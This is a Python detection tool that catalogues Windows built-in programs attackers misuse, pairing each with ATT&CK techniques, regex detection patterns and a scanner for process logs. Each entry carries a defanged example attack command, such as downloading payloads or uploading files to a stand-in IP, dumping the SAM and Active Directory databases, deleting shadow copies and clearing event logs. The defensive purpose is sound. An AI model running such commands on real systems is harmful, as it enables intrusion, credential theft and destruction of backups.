#!/usr/bin/env python3
"""LOLBIN abuse mapper: a guide to the everyday Windows tools attackers borrow
("living off the land"), with how to spot each one being misused.

Each entry has what the tool is normally for, how attackers abuse it, the MITRE ATT&CK
technique (v20.1), and detection patterns: command-line shapes that are rare in normal use.
Paste a command to check it against every pattern, or scan process events to find
borrowed tools being misused. Examples are defanged and harmless: this is a field guide,
not a recipe book.

Built on one assumption: attackers routinely use AI agents, and agents love built-in tools:
they're already installed, signed by Microsoft, allowed by most controls, and well
documented, so a model knows exactly how to use them.
"""
from __future__ import annotations

import argparse
import importlib.util
import json
import re
import sys
from pathlib import Path

REPO = Path(__file__).resolve().parent.parent

GUIDE = [
    {"name": "certutil.exe", "normal": "Manages certificates.", "abuse": "Downloads files from the internet and decodes base64-hidden files.",
     "techniques": ["T1105", "T1140"], "patterns": [(r"-urlcache|-verifyctl", "downloads a file"), (r"-decode(hex)?\b", "decodes a hidden file")],
     "benign": "certutil -store my", "suspicious": "certutil -urlcache -split -f hxxp://203.0.113.5/a.txt a.exe"},
    {"name": "bitsadmin.exe", "normal": "Manages background file transfers (Windows Update uses BITS).", "abuse": "Downloads tools quietly, and can keep a job that re-runs a program.",
     "techniques": ["T1197", "T1105"], "patterns": [(r"/transfer|/addfile", "starts a download"), (r"/setnotifycmdline", "runs a program when a job finishes")],
     "benign": "bitsadmin /list", "suspicious": "bitsadmin /transfer job hxxp://203.0.113.5/u.exe C:\\Users\\Public\\u.exe"},
    {"name": "mshta.exe", "normal": "Runs old HTML applications (.hta).", "abuse": "Runs script from a web address or an inline javascript: line.",
     "techniques": ["T1218.005"], "patterns": [(r"https?://|hxxps?://", "runs content from the internet"), (r"javascript:|vbscript:", "runs inline script")],
     "benign": "mshta.exe C:\\Program Files\\Vendor\\setup.hta", "suspicious": "mshta hxxp://203.0.113.5/page.hta"},
    {"name": "rundll32.exe", "normal": "Runs functions inside Windows DLLs.", "abuse": "Runs attacker DLLs from user folders, or script through javascript:.",
     "techniques": ["T1218.011"], "patterns": [(r"\\(temp|downloads|public|appdata)\\[^,]*\.dll", "loads a DLL from a user folder"), (r"javascript:", "runs inline script")],
     "benign": "rundll32.exe shell32.dll,Control_RunDLL", "suspicious": "rundll32 C:\\Users\\a\\AppData\\Roaming\\x.dll,Start"},
    {"name": "regsvr32.exe", "normal": "Registers DLLs.", "abuse": "Runs a script fetched from a web address ('Squiblydoo').",
     "techniques": ["T1218.010"], "patterns": [(r"/i:\s*(https?|hxxps?)://", "fetches a scriptlet from the internet"), (r"scrobj\.dll", "uses the script engine DLL")],
     "benign": "regsvr32 /s C:\\Program Files\\Vendor\\plugin.dll", "suspicious": "regsvr32 /s /n /u /i:hxxp://203.0.113.5/x.sct scrobj.dll"},
    {"name": "msiexec.exe", "normal": "Installs software packages.", "abuse": "Installs a package straight from a web address.",
     "techniques": ["T1218.007"], "patterns": [(r"/i\s*\"?(https?|hxxps?)://", "installs from the internet"), (r"/q(n)?\b.*(https?|hxxps?)://", "installs silently from the internet")],
     "benign": "msiexec /i C:\\Installers\\app.msi", "suspicious": "msiexec /q /i hxxp://203.0.113.5/p.msi"},
    {"name": "wmic.exe", "normal": "Queries system information.", "abuse": "Runs commands on other machines and lists security products.",
     "techniques": ["T1047"], "patterns": [(r"/node:", "targets another machine"), (r"process\s+call\s+create", "starts a process"), (r"antivirusproduct", "lists antivirus")],
     "benign": "wmic os get caption", "suspicious": "wmic /node:fs-01 process call create \"cmd /c whoami\""},
    {"name": "powershell.exe", "normal": "Windows' scripting shell; admins use it all day.", "abuse": "Hidden windows, encoded commands, download-and-run.",
     "techniques": ["T1059.001", "T1027"], "patterns": [(r"-e(nc(odedcommand)?)?\s+[A-Za-z0-9+/=]{20,}", "runs an encoded command"), (r"-w(indowstyle)?\s+hidden", "hides its window"),
                                                       (r"downloadstring|downloadfile|invoke-webrequest|\biwr\b|\biex\b|invoke-expression", "downloads and runs code"), (r"-ep\s+bypass|-executionpolicy\s+bypass", "bypasses the script policy")],
     "benign": "powershell Get-Service", "suspicious": "powershell -nop -w hidden -enc SQBFAFgA..."},
    {"name": "cmd.exe", "normal": "The classic command prompt.", "abuse": "Glues other tools together; carets and odd quoting hide keywords.",
     "techniques": ["T1059.003"], "patterns": [(r"\^[a-z]\^|[a-z]\^[a-z]\^", "hides words with carets"), (r"/c\s+.*(powershell|mshta|certutil|bitsadmin)", "launches another borrowed tool")],
     "benign": "cmd /c dir", "suspicious": "cmd /c p^o^w^e^r^s^h^e^l^l -nop ..."},
    {"name": "msbuild.exe", "normal": "Builds .NET projects for developers.", "abuse": "Compiles and runs code hidden inside a project file.",
     "techniques": ["T1127.001"], "patterns": [(r"\\(temp|downloads|public|appdata)\\[^ ]*\.(xml|csproj|proj)", "builds a project from a user folder")],
     "benign": "msbuild C:\\src\\app\\app.sln", "suspicious": "msbuild C:\\Users\\Public\\t.xml"},
    {"name": "installutil.exe", "normal": "Installs .NET services.", "abuse": "Runs code in a DLL's uninstall routine.",
     "techniques": ["T1218.004"], "patterns": [(r"/u\b.*\\(temp|downloads|public|appdata)\\", "runs an uninstall routine from a user folder")],
     "benign": "installutil C:\\Program Files\\Vendor\\svc.exe", "suspicious": "installutil /logfile= /u C:\\Users\\Public\\x.dll"},
    {"name": "cmstp.exe", "normal": "Installs connection profiles (rare today).", "abuse": "Runs commands from a crafted profile, sometimes skipping UAC.",
     "techniques": ["T1218.003"], "patterns": [(r"/au?\s|/s\s.*\.inf", "installs a profile silently")],
     "benign": "(almost never used)", "suspicious": "cmstp /s /ns C:\\Users\\Public\\x.inf"},
    {"name": "forfiles.exe", "normal": "Runs a command for each matching file.", "abuse": "Starts other programs indirectly, hiding the real parent.",
     "techniques": ["T1202"], "patterns": [(r"/c\s+.*(powershell|mshta|rundll32|\\(temp|downloads|public|appdata)\\)", "launches a script host or a program from a user folder, indirectly")],
     "benign": "forfiles /p C:\\logs /m *.log /d -30 /c \"cmd /c del @path\"", "suspicious": "forfiles /p c:\\windows\\system32 /m notepad.exe /c \"cmd /c C:\\Users\\Public\\u.exe\""},
    {"name": "schtasks.exe", "normal": "Manages scheduled tasks.", "abuse": "Creates tasks that re-run malware, often as SYSTEM or on another machine.",
     "techniques": ["T1053.005"], "patterns": [(r"/create\b.*/ru\s+system", "creates a task that runs as SYSTEM"), (r"/create\b.*/s\s+\S+", "creates a task on another machine"),
                                              (r"/create\b.*\\(temp|downloads|public|appdata)\\", "schedules a program from a user folder")],
     "benign": "schtasks /query", "suspicious": "schtasks /create /tn upd /tr C:\\Users\\Public\\u.exe /sc onlogon /ru system"},
    {"name": "reg.exe", "normal": "Reads and edits the registry.", "abuse": "Saves the password database hives, or adds start-up entries.",
     "techniques": ["T1003.002", "T1112"], "patterns": [(r"save\s+hklm\\(sam|security|system)", "copies the password database"), (r"add\s+.*\\currentversion\\run", "adds a start-up entry")],
     "benign": "reg query HKLM\\Software\\Vendor", "suspicious": "reg save HKLM\\SAM C:\\Users\\Public\\s.hiv"},
    {"name": "vssadmin.exe", "normal": "Manages shadow copies (Windows' built-in backups).", "abuse": "Deletes them right before ransomware encrypts.",
     "techniques": ["T1490"], "patterns": [(r"delete\s+shadows", "deletes the built-in backups"), (r"resize\s+shadowstorage", "shrinks backup storage to wipe it")],
     "benign": "vssadmin list shadows", "suspicious": "vssadmin delete shadows /all /quiet"},
    {"name": "wevtutil.exe", "normal": "Manages event logs.", "abuse": "Clears logs to cover tracks.",
     "techniques": ["T1685.005"], "patterns": [(r"\bcl\b|clear-log", "clears an event log")],
     "benign": "wevtutil qe System /c:5", "suspicious": "wevtutil cl Security"},
    {"name": "netsh.exe", "normal": "Network configuration.", "abuse": "Opens firewall holes and sets up port forwarding to tunnel traffic.",
     "techniques": ["T1090"], "patterns": [(r"portproxy\s+add", "forwards a port"), (r"firewall\s+(add|set).*(allow|disable)|advfirewall\s+set\s+\S+\s+state\s+off", "opens or turns off the firewall")],
     "benign": "netsh interface ip show config", "suspicious": "netsh interface portproxy add v4tov4 listenport=8443 connectaddress=203.0.113.5"},
    {"name": "curl.exe", "normal": "Built into Windows 10 and later for web requests.", "abuse": "Downloads tools and uploads stolen data.",
     "techniques": ["T1105", "T1567"], "patterns": [(r"-o\s+\S*\\(temp|public|appdata)\\", "saves a download into a user folder"), (r"(-T|--upload-file|--data-binary\s+@|-F\s+\S*=@)", "uploads a file")],
     "benign": "curl -I hxxps://intranet.corp.example", "suspicious": "curl -F f=@C:\\Users\\Public\\u.zip hxxps://203.0.113.5/up"},
    {"name": "tar.exe", "normal": "Built into Windows 10 and later for archives.", "abuse": "Packs stolen files before sending them out.",
     "techniques": ["T1560.001"], "patterns": [(r"-c\w*f\s+\S*\\(temp|public|appdata)\\", "builds an archive in a user folder")],
     "benign": "tar -xf C:\\Downloads\\tools.zip", "suspicious": "tar -czf C:\\Users\\Public\\f.tgz C:\\Finance"},
    {"name": "ntdsutil.exe", "normal": "Maintains the Active Directory database on domain controllers.", "abuse": "Copies the whole domain password database.",
     "techniques": ["T1003.003"], "patterns": [(r"ifm|create\s+full", "makes a copy of the AD database")],
     "benign": "ntdsutil \"activate instance ntds\" files info", "suspicious": "ntdsutil \"ac i ntds\" \"ifm\" \"create full C:\\temp\\x\" q q"},
    {"name": "nltest.exe", "normal": "Tests domain connections.", "abuse": "Maps domain trusts and domain controllers during recon.",
     "techniques": ["T1482"], "patterns": [(r"/domain_trusts|/dclist", "maps the domain")],
     "benign": "nltest /sc_query:corp", "suspicious": "nltest /domain_trusts /all_trusts"},
    {"name": "sc.exe", "normal": "Manages services.", "abuse": "Creates services that run malware, or stops security services.",
     "techniques": ["T1543.003", "T1569.002"], "patterns": [(r"create\s+\S+\s+binpath=", "creates a service"), (r"(stop|config)\s+\S*(sense|defend|edr|sysmon|backup)", "stops or changes a security service")],
     "benign": "sc query wuauserv", "suspicious": "sc create upd binPath= C:\\Users\\Public\\u.exe start= auto"},
]
_COMPILED = {g["name"]: [(re.compile(p, re.I), why) for p, why in g["patterns"]] for g in GUIDE}


def _load(path: Path, name: str):
    if not path.is_file():
        return None
    spec = importlib.util.spec_from_file_location(name, path)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


PE = _load(REPO / "shared" / "samples" / "process_events.py", "secops_pe_lolbin")


def _defang(s: str) -> str:
    return re.sub(r"\bhttp(s?)://", r"hxxp\1://", s, flags=re.I)


def check(command: str) -> dict:
    """Which borrowed tool a command uses, and which misuse patterns it matches."""
    cmd = str(command or "")[:4000]
    if not cmd.strip():
        raise ValueError("Paste a command line.")
    low = cmd.lower()
    hits = []
    for g in GUIDE:
        base = g["name"][:-4]
        if not re.search(rf"(^|[\\/\s\"']){re.escape(base)}(\.exe)?(\s|\"|$)", low):
            continue
        matched = [why for rx, why in _COMPILED[g["name"]] if rx.search(cmd)]
        hits.append({"tool": g["name"], "matched": matched, "techniques": g["techniques"], "abuse": g["abuse"], "normal": g["normal"]})
    level = "bad" if any(h["matched"] for h in hits) else "warn" if hits else "good"
    return {"command": _defang(cmd), "hits": hits, "level": level,
            "label": "Looks like misuse" if level == "bad" else "Uses a borrowed tool, in a normal-looking way" if hits else "No borrowed Windows tools spotted"}


def scan(events: list[dict]) -> dict:
    """Group misuse by tool, machine and pattern, so a daily admin habit shows as one routine line."""
    groups = {}
    names = {g["name"] for g in GUIDE}
    for e in events:
        n = PE.name(e["image"])
        if n not in names:
            continue
        matched = tuple(why for rx, why in _COMPILED[n] if rx.search(e["command_line"]))
        if not matched:
            continue
        g = groups.setdefault((n, e["host"], matched), {"tool": n, "host": e["host"], "matched": list(matched), "count": 0, "days": set(),
                                                        "first": e["time"], "last": e["time"], "example": _defang(e["command_line"])[:300], "parent": PE.name(e["parent_image"]), "user": e["user"]})
        g["count"] += 1
        g["days"].add(e["time"][:10])
        g["last"] = e["time"]
    rows = []
    for g in groups.values():
        g["routine"] = len(g["days"]) >= 5
        g["days"] = len(g["days"])
        rows.append(g)
    rows.sort(key=lambda g: (g["routine"], g["last"]), reverse=False)
    rows.sort(key=lambda g: g["routine"])
    used = sum(1 for e in events if PE.name(e["image"]) in names)
    return {"events": len(events), "borrowed_runs": used, "groups": rows,
            "new": sum(1 for g in rows if not g["routine"]), "routine": sum(1 for g in rows if g["routine"])}


def _scan_api(body):
    if body.get("sample"):
        return scan(PE.parse(PE.to_csv()))
    t = body.get("records")
    if not isinstance(t, str):
        raise ValueError("Send process events as text (CSV or JSON).")
    return scan(PE.parse(t))


API = {"guide": lambda body: {"guide": [{k: v for k, v in g.items() if k != "patterns"} | {"patterns": [w for _, w in g["patterns"]]} for g in GUIDE]},
       "check": lambda body: check(body.get("command")), "scan": _scan_api}


def main(argv=None) -> int:
    p = argparse.ArgumentParser(description="Check a command for borrowed Windows tools, or scan process events.")
    p.add_argument("command", nargs="?", help="A command line to check.")
    p.add_argument("--scan", nargs="?", const="", metavar="EVENTS", help="Scan process events (default: the shared sample).")
    a = p.parse_args(argv)
    try:
        if a.scan is not None:
            r = scan(PE.parse(Path(a.scan).read_text(encoding="utf-8") if a.scan else PE.to_csv()))
            print(f"{r['borrowed_runs']} runs of borrowed tools in {r['events']:,} events; {r['new']} unusual pattern(s), {r['routine']} routine.")
            for g in r["groups"]:
                print(f"  {'routine ' if g['routine'] else 'UNUSUAL '}{g['tool']} on {g['host']} x{g['count']}: {', '.join(g['matched'])}\n      {g['example']}")
            return 0
        if a.command:
            r = check(a.command)
            print(r["label"])
            for h in r["hits"]:
                print(f"  {h['tool']}: {', '.join(h['matched']) or 'no misuse pattern'} ({', '.join(h['techniques'])})")
            return 0
        for g in GUIDE:
            print(f"{g['name']:<15} {g['abuse']}")
    except (OSError, ValueError) as exc:
        print(f"error: {exc}", file=sys.stderr)
        return 2
    return 0


if __name__ == "__main__":
    sys.exit(main())
